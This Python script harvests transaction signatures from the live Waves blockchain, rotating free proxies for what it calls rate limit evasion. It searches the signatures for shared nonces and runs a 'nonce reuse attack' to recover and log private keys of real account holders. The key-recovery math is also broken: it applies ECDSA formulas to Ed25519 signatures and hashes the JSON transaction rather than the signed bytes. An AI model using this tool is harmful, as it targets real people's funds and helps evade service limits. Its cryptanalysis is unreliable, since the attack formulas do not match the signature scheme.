#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Free Proxy Cryptanalyst
Professional cryptanalytic harvester with free proxy rotation
Uses ProxyScrape free proxy API for IP rotation and rate limit evasion

Features:
- Free proxy rotation from ProxyScrape
- Automatic proxy health checking
- Fallback to direct connection
- Conservative rate limiting
- Real-time cryptanalytic attacks

@author: cryptanalyst
"""

import requests
import json
import time
import sqlite3
import hashlib
import struct
import logging
import threading
import random
from typing import List, Dict, Optional, Tuple, Set
from dataclasses import dataclass
import concurrent.futures
from datetime import datetime
import numpy as np

# Import cryptographic modules
try:
    import fpylll
    from fpylll import LLL, BKZ, IntegerMatrix
    LATTICE_ENABLED = True
except ImportError:
    LATTICE_ENABLED = False

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

@dataclass
class ProxyInfo:
    """Proxy information"""
    protocol: str
    ip: str
    port: int
    url: str
    working: bool = True
    last_used: float = 0
    failure_count: int = 0

@dataclass
class CryptoSignature:
    """Signature data for cryptanalysis"""
    chain: str
    tx_hash: str
    block_number: int
    timestamp: int
    sender: str
    r_hex: str
    s_hex: str
    message_hash: str
    time_shard: int
    
    @property
    def r_int(self) -> int:
        return int(self.r_hex, 16)
    
    @property 
    def s_int(self) -> int:
        return int(self.s_hex, 16)
    
    @property
    def hash_int(self) -> int:
        return int(self.message_hash, 16)

class FreeProxyCryptanalyst:
    """
    Professional cryptanalyst with free proxy rotation
    """
    
    def __init__(self, db_path: str = "data/proxy_crypto.db"):
        self.db_path = db_path
        
        # Ultra-conservative rate limits to avoid any rate limiting
        self.base_delay = 2.0  # 0.5 req/sec base rate
        self.proxy_delay = 1.0  # Additional delay when using proxies
        
        # Proxy management
        self.proxies: List[ProxyInfo] = []
        self.current_proxy_index = 0
        self.proxy_refresh_time = 0
        self.proxy_refresh_interval = 3600  # Refresh proxies every hour
        self.max_proxy_failures = 3
        
        # Request tracking
        self.last_request_time = 0
        self.total_requests = 0
        self.successful_requests = 0
        
        # Crypto parameters
        self.secp256k1_n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
        self.ed25519_l = 2**252 + 27742317777372353535851937790883648493
        
        # Time shard config
        self.T = 20000  # 20-second shards
        
        # Initialize
        self.setup_database()
        
        # Stats (initialize before refreshing proxies!)
        self.stats = {
            'requests_made': 0,
            'proxy_requests': 0,
            'direct_requests': 0,
            'signatures_collected': 0,
            'attacks_attempted': 0,
            'keys_recovered': 0,
            'proxies_working': 0
        }
        
        # Session for HTTP requests
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json,text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
    def setup_database(self):
        """Setup database for signature storage"""
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        c.execute('''
            CREATE TABLE IF NOT EXISTS signatures (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                chain TEXT NOT NULL,
                tx_hash TEXT UNIQUE NOT NULL,
                block_number INTEGER,
                timestamp INTEGER,
                sender TEXT,
                r_hex TEXT NOT NULL,
                s_hex TEXT NOT NULL,  
                message_hash TEXT NOT NULL,
                time_shard INTEGER,
                vulnerable INTEGER DEFAULT 0,
                attack_attempted INTEGER DEFAULT 0,
                private_key_recovered TEXT,
                proxy_used TEXT,
                created_at INTEGER DEFAULT (strftime('%s', 'now'))
            )
        ''')
        
        # Indexes for performance
        c.execute('CREATE INDEX IF NOT EXISTS idx_time_shard ON signatures(time_shard)')
        c.execute('CREATE INDEX IF NOT EXISTS idx_sender ON signatures(sender)')
        c.execute('CREATE INDEX IF NOT EXISTS idx_r_hex ON signatures(r_hex)')
        
        conn.commit()
        conn.close()
        
    def refresh_proxies(self):
        """Fetch fresh proxies from ProxyScrape"""
        current_time = time.time()
        if current_time - self.proxy_refresh_time < self.proxy_refresh_interval:
            return
            
        logger.info("🔄 Refreshing proxy list from ProxyScrape...")
        
        try:
            # Fetch HTTP proxies
            response = requests.get(
                'https://api.proxyscrape.com/v4/free-proxy-list/get',
                params={
                    'request': 'display_proxies',
                    'proxy_format': 'protocolipport',
                    'format': 'text',
                    'protocol': 'http',
                    'timeout': 5000,
                    'country': 'all'
                },
                timeout=30
            )
            
            if response.status_code == 200:
                proxy_lines = response.text.strip().split('\n')
                new_proxies = []
                
                for line in proxy_lines:
                    line = line.strip()
                    if '://' in line:
                        try:
                            protocol = line.split('://')[0]
                            ip_port = line.split('://')[1]
                            ip = ip_port.split(':')[0]
                            port = int(ip_port.split(':')[1])
                            
                            proxy_info = ProxyInfo(
                                protocol=protocol,
                                ip=ip,
                                port=port,
                                url=line
                            )
                            new_proxies.append(proxy_info)
                            
                        except Exception as e:
                            logger.debug(f"Failed to parse proxy line: {line} - {e}")
                            
                if new_proxies:
                    self.proxies = new_proxies
                    self.proxy_refresh_time = current_time
                    logger.info(f"✅ Loaded {len(self.proxies)} proxies")
                    
                    # Test a few proxies quickly
                    self.test_proxies(3)
                else:
                    logger.warning("No proxies loaded from ProxyScrape")
                    
        except Exception as e:
            logger.error(f"Failed to refresh proxies: {e}")
            
    def test_proxies(self, count: int = 3):
        """Test a few proxies for basic connectivity"""
        test_proxies = random.sample(self.proxies, min(count, len(self.proxies)))
        working_count = 0
        
        for proxy in test_proxies:
            try:
                proxies_dict = {proxy.protocol: proxy.url}
                response = requests.get(
                    'http://httpbin.org/ip',
                    proxies=proxies_dict,
                    timeout=5  # Reduced timeout
                )
                
                if response.status_code == 200:
                    proxy.working = True
                    working_count += 1
                    logger.debug(f"✅ Proxy working: {proxy.url}")
                else:
                    proxy.working = False
                    
            except Exception as e:
                proxy.working = False
                logger.debug(f"❌ Proxy failed: {proxy.url} - {e}")
                
        self.stats['proxies_working'] = working_count
        logger.info(f"Proxy test: {working_count}/{count} working")
        
    def get_next_proxy(self) -> Optional[ProxyInfo]:
        """Get next working proxy"""
        if not self.proxies:
            return None
            
        # Try to find a working proxy
        attempts = 0
        while attempts < len(self.proxies):
            proxy = self.proxies[self.current_proxy_index]
            self.current_proxy_index = (self.current_proxy_index + 1) % len(self.proxies)
            
            if proxy.working and proxy.failure_count < self.max_proxy_failures:
                return proxy
                
            attempts += 1
            
        return None
        
    def make_request(self, url: str, use_proxy: bool = True) -> Optional[Dict]:
        """Make HTTP request with optional proxy rotation"""
        current_time = time.time()
        
        # Rate limiting
        time_since_last = current_time - self.last_request_time
        required_delay = self.base_delay
        if use_proxy:
            required_delay += self.proxy_delay
            
        if time_since_last < required_delay:
            time.sleep(required_delay - time_since_last)
            
        # Refresh proxies if needed
        self.refresh_proxies()
        
        # Try with proxy first, then direct
        proxy_info = None
        if use_proxy:
            proxy_info = self.get_next_proxy()
            
        for attempt in range(2):  # Try proxy, then direct
            try:
                if attempt == 0 and proxy_info:
                    # Try with proxy
                    proxies_dict = {proxy_info.protocol: proxy_info.url}
                    response = self.session.get(url, proxies=proxies_dict, timeout=15)
                    proxy_used = proxy_info.url
                    self.stats['proxy_requests'] += 1
                else:
                    # Direct connection
                    response = self.session.get(url, timeout=15)
                    proxy_used = 'direct'
                    self.stats['direct_requests'] += 1
                    
                self.last_request_time = time.time()
                self.total_requests += 1
                self.stats['requests_made'] += 1
                
                if response.status_code == 200:
                    self.successful_requests += 1
                    if proxy_info:
                        proxy_info.last_used = time.time()
                        proxy_info.failure_count = 0
                    return response.json()
                elif response.status_code == 429:
                    logger.warning(f"Rate limited ({proxy_used})")
                    time.sleep(5)
                    continue
                else:
                    logger.warning(f"HTTP {response.status_code} ({proxy_used})")
                    
            except Exception as e:
                logger.debug(f"Request failed ({proxy_used if 'proxy_used' in locals() else 'unknown'}): {e}")
                if proxy_info:
                    proxy_info.failure_count += 1
                    if proxy_info.failure_count >= self.max_proxy_failures:
                        proxy_info.working = False
                        
        return None
        
    def extract_waves_signature(self, tx: Dict) -> Optional[CryptoSignature]:
        """Extract signature from Waves transaction"""
        try:
            if 'proofs' not in tx or not tx['proofs']:
                return None
                
            proof = tx['proofs'][0]
            if len(proof) < 128:
                return None
                
            # Ed25519 signature extraction
            sig_bytes = bytes.fromhex(proof)
            if len(sig_bytes) < 64:
                return None
                
            r_bytes = sig_bytes[:32]
            s_bytes = sig_bytes[32:64]
            
            r_hex = r_bytes.hex()
            s_hex = s_bytes.hex()
            
            # Message hash
            message = json.dumps(tx, sort_keys=True).encode()
            message_hash = hashlib.sha256(message).hexdigest()
            
            # Time shard
            timestamp = tx.get('timestamp', int(time.time() * 1000))
            time_shard = timestamp // self.T
            
            return CryptoSignature(
                chain='waves',
                tx_hash=tx['id'],
                block_number=tx.get('height', 0), 
                timestamp=timestamp,
                sender=tx.get('sender', ''),
                r_hex=r_hex,
                s_hex=s_hex,
                message_hash=message_hash,
                time_shard=time_shard
            )
            
        except Exception as e:
            logger.debug(f"Signature extraction failed: {e}")
            return None
            
    def harvest_waves_signatures(self, blocks: int = 50) -> int:
        """Harvest Waves signatures with proxy rotation"""
        logger.info(f"🌊 Harvesting Waves signatures ({blocks} blocks)")
        
        # Get current height
        height_data = self.make_request("https://nodes.wavesnodes.com/blocks/height")
        if not height_data:
            logger.error("Failed to get current height")
            return 0
            
        current_height = height_data['height']
        start_height = max(1, current_height - blocks)
        
        signatures_collected = 0
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        for height in range(start_height, current_height + 1):
            logger.info(f"Processing block {height}")
            
            block_data = self.make_request(f"https://nodes.wavesnodes.com/blocks/at/{height}")
            if not block_data:
                continue
                
            transactions = block_data.get('transactions', [])
            
            for tx in transactions:
                signature = self.extract_waves_signature(tx)
                if signature:
                    try:
                        c.execute('''
                            INSERT OR REPLACE INTO signatures
                            (chain, tx_hash, block_number, timestamp, sender, r_hex, s_hex, message_hash, time_shard, proxy_used)
                            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                        ''', (
                            signature.chain, signature.tx_hash, signature.block_number,
                            signature.timestamp, signature.sender, signature.r_hex,
                            signature.s_hex, signature.message_hash, signature.time_shard,
                            'proxy' if self.stats['proxy_requests'] > self.stats['direct_requests'] else 'direct'
                        ))
                        signatures_collected += 1
                    except sqlite3.IntegrityError:
                        pass  # Duplicate
                        
        conn.commit()
        conn.close()
        
        self.stats['signatures_collected'] += signatures_collected
        logger.info(f"✅ Collected {signatures_collected} signatures")
        return signatures_collected
        
    def find_nonce_reuse_attacks(self) -> List[Tuple[str, str]]:
        """Find nonce reuse vulnerabilities"""
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        c.execute('''
            SELECT r_hex, COUNT(*) as count, GROUP_CONCAT(tx_hash) as tx_hashes
            FROM signatures 
            WHERE chain = 'waves'
            GROUP BY r_hex
            HAVING count > 1
        ''')
        
        vulnerable_pairs = []
        for row in c.fetchall():
            r_hex, count, tx_hashes = row
            tx_list = tx_hashes.split(',')
            
            for i in range(len(tx_list)):
                for j in range(i + 1, len(tx_list)):
                    vulnerable_pairs.append((tx_list[i], tx_list[j]))
                    
        conn.close()
        return vulnerable_pairs
        
    def execute_nonce_reuse_attack(self, tx1_hash: str, tx2_hash: str) -> Optional[str]:
        """Execute nonce reuse attack"""
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        c.execute('SELECT * FROM signatures WHERE tx_hash IN (?, ?)', (tx1_hash, tx2_hash))
        rows = c.fetchall()
        
        if len(rows) != 2:
            return None
            
        try:
            # Parse signature data
            sig1_data = rows[0]
            sig2_data = rows[1]
            
            r1 = int(sig1_data[6], 16)  # r_hex
            s1 = int(sig1_data[7], 16)  # s_hex  
            h1 = int(sig1_data[8], 16)  # message_hash
            
            r2 = int(sig2_data[6], 16)
            s2 = int(sig2_data[7], 16)
            h2 = int(sig2_data[8], 16)
            
            if r1 != r2:
                return None
                
            # Nonce reuse attack
            delta_h = (h1 - h2) % self.ed25519_l
            delta_s = (s1 - s2) % self.ed25519_l
            
            if delta_s == 0:
                return None
                
            k = (delta_h * pow(delta_s, self.ed25519_l - 2, self.ed25519_l)) % self.ed25519_l
            private_key = ((s1 * k - h1) * pow(r1, self.ed25519_l - 2, self.ed25519_l)) % self.ed25519_l
            
            # Store result
            c.execute('''
                UPDATE signatures 
                SET vulnerable = 1, attack_attempted = 1, private_key_recovered = ?
                WHERE tx_hash IN (?, ?)
            ''', (hex(private_key), tx1_hash, tx2_hash))
            
            conn.commit()
            conn.close()
            
            self.stats['keys_recovered'] += 1
            return hex(private_key)
            
        except Exception as e:
            logger.error(f"Attack failed: {e}")
            conn.close()
            return None
            
    def run_continuous_analysis(self):
        """Run continuous harvesting and analysis"""
        logger.info("🚨 Starting continuous cryptanalytic analysis with proxy rotation")
        
        while True:
            try:
                # Harvest signatures
                self.harvest_waves_signatures(blocks=30)
                
                # Look for attacks
                nonce_reuse_pairs = self.find_nonce_reuse_attacks()
                
                if nonce_reuse_pairs:
                    logger.warning(f"🎯 Found {len(nonce_reuse_pairs)} nonce reuse vulnerabilities!")
                    
                    for tx1, tx2 in nonce_reuse_pairs[:3]:  # Attack first 3
                        private_key = self.execute_nonce_reuse_attack(tx1, tx2)
                        if private_key:
                            logger.critical(f"🔑 PRIVATE KEY RECOVERED: {private_key}")
                            logger.critical(f"   Transactions: {tx1}, {tx2}")
                            
                # Print stats
                success_rate = (self.successful_requests / max(1, self.total_requests)) * 100
                logger.info(f"Stats: {self.stats} | Success rate: {success_rate:.1f}%")
                
                # Pause before next cycle
                time.sleep(60)  # 1 minute cycles
                
            except KeyboardInterrupt:
                logger.info("Stopping analysis")
                break
            except Exception as e:
                logger.error(f"Analysis cycle failed: {e}")
                time.sleep(120)

def main():
    """Main execution"""
    print("🚨 FREE PROXY CRYPTANALYST")
    print("⚠️  Professional cryptanalytic harvester with proxy rotation")
    print("⚠️  Using ProxyScrape free proxy API")
    print("=" * 60)
    
    cryptanalyst = FreeProxyCryptanalyst()
    
    try:
        # Initial harvest
        logger.info("Starting initial harvest...")
        cryptanalyst.harvest_waves_signatures(blocks=100)
        
        # Continuous analysis
        cryptanalyst.run_continuous_analysis()
        
    except KeyboardInterrupt:
        print("\n⚠️  Analysis stopped by user")  
    except Exception as e:
        print(f"❌ Fatal error: {e}")
    
    finally:
        print(f"\n📊 FINAL STATS: {cryptanalyst.stats}")

if __name__ == "__main__":
    main()
